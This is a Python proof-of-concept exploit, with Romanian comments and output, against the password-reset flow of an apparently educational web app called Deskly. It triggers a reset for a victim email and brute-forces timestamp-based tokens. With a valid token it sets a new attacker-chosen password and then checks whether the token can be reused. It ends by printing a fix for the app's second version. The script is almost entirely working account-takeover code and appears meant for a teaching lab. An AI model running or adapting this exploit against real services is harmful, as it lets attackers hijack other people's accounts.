import requests
import time
import argparse


def generate_predictable_tokens(around_time: int = None, window: int = 5) -> list:
    if around_time is None:
        around_time = int(time.time())
    tokens = [str(t) for t in range(around_time - window, around_time + window + 1)]
    return tokens


def attack_predictable_token(target: str, email: str):
    print(f"\n{'='*60}")
    print(f"[PoC] Token Reset Predictibil – Deskly v1")
    print(f"[PoC] Target: {target}")
    print(f"[PoC] Email victim: {email}")
    print(f"{'='*60}\n")

    session = requests.Session()

    t_before = int(time.time())
    print(f"[1] Timestamp înainte de cerere: {t_before}")

    resp = session.post(
        f"{target}/forgot-password",
        data={"email": email},
        allow_redirects=True,
        timeout=5
    )
    t_after = int(time.time())
    print(f"[2] Timestamp după cerere:       {t_after}")
    print(f"[3] Fereastra de atac: {t_before} – {t_after} ({t_after - t_before + 1} tokene)")
    tokens = generate_predictable_tokens(t_before, window=t_after - t_before + 2)
    print(f"\n[4] Testăm {len(tokens)} token-uri posibile...")

    found_token = None
    for token in tokens:
        url = f"{target}/reset-password/{token}"
        r = session.get(url, timeout=5)
        if "Token invalid" not in r.text and "Setare parolă nouă" in r.text:
            print(f"  [✓] TOKEN GĂSIT: {token}")
            print(f"  [✓] URL: {url}")
            found_token = token
            break
        else:
            print(f"  [✗] Token {token} – invalid")

    if found_token:
        print(f"\n[5] Resetăm parola pentru {email}...")
        r = session.post(
            f"{target}/reset-password/{found_token}",
            data={"password": "HackedByAttacker"},
            allow_redirects=True,
            timeout=5
        )
        if "succes" in r.text.lower() or "login" in r.url:
            print(f"  [✓] PAROLĂ RESETATĂ CU SUCCES!")
            print(f"  [✓] Atacatorul controlează acum contul: {email}")

        print(f"\n[6] Testăm reutilizarea token-ului (token-ul trebuie să fie invalid acum)...")
        r2 = session.get(f"{target}/reset-password/{found_token}", timeout=5)
        if "Token invalid" in r2.text:
            print(f"  [✓] Token invalidat după utilizare (fix aplicat)")
        else:
            print(f"  [✗] Token ÎNCĂ VALID după utilizare! → Vulnerabilitate reutilizare confirmată")
    else:
        print(f"\n[!] Token negăsit în fereastra de timp. Extindeți --window.")

    return found_token


def demonstrate_token_reuse(target: str, email: str):
    print(f"\n{'='*60}")
    print(f"[PoC] Demonstrare Reutilizare Token – v1")
    print(f"{'='*60}\n")

    session = requests.Session()

    # Cerere reset
    session.post(f"{target}/forgot-password", data={"email": email}, timeout=5)
    token = str(int(time.time()))

    # Prima utilizare
    r1 = session.get(f"{target}/reset-password/{token}", timeout=5)
    if "Setare parolă nouă" in r1.text:
        print(f"[1] Prima accesare a token-ului: VALID ✓")

        # Reset parolă
        session.post(
            f"{target}/reset-password/{token}",
            data={"password": "NewPass1"},
            timeout=5
        )
        print(f"[2] Parola resetată cu token-ul.")

        # A doua utilizare (trebuie să fie invalid, dar în v1 nu este)
        r2 = session.get(f"{target}/reset-password/{token}", timeout=5)
        if "Setare parolă nouă" in r2.text:
            print(f"[3] A doua accesare: ÎNCĂ VALID! → Reutilizare confirmată ✗")
            print(f"    → Atacatorul poate schimba parola din nou folosind același link!")
        else:
            print(f"[3] A doua accesare: INVALID → Token one-time funcționează ✓")
    else:
        print(f"[!] Token-ul nu a fost găsit. Verificați că aplicația rulează.")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="PoC Token Reset Attack – Deskly")
    parser.add_argument("--target", default="http://127.0.0.1:5000", help="URL v1")
    parser.add_argument("--email", default="admin@deskly.com", help="Email victimă")
    args = parser.parse_args()

    print("\n[!] ATENȚIE: Script creat exclusiv pentru scopuri educaționale.")

    attack_predictable_token(args.target, args.email)
    demonstrate_token_reuse(args.target, args.email)

    print(f"\n{'='*60}")
    print(f"[→] Fix în v2:")
    print(f"    token = secrets.token_urlsafe(32)  # 256 biți entropie")
    print(f"    expires_at = time.time() + 900      # expiră în 15 minute")
    print(f"    token_data['used'] = True            # invalidat după prima utilizare")
    print(f"{'='*60}")
